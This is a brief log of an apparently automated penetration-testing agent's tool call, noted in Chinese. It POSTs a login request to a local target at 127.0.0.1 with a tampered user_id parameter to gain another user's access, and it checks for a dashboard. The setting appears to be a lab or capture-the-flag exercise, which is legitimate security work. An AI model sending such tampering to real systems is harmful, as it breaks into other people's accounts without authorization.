# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 尝试篡改登录表单中的user_id参数实现越权

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~5s, 若返回dashboard则确认user_id篡改可越权","directly_call_identifier":"login_with_different_user_id","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"headers":"","https":"auto","method":"POST","post-params":"username=test\u0026user_id=10033\u0026password=test","redirect-times":5,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:32772/password/test"},"human_readable_thought":"尝试篡改登录表单中的user_id参数实现越权"}
```

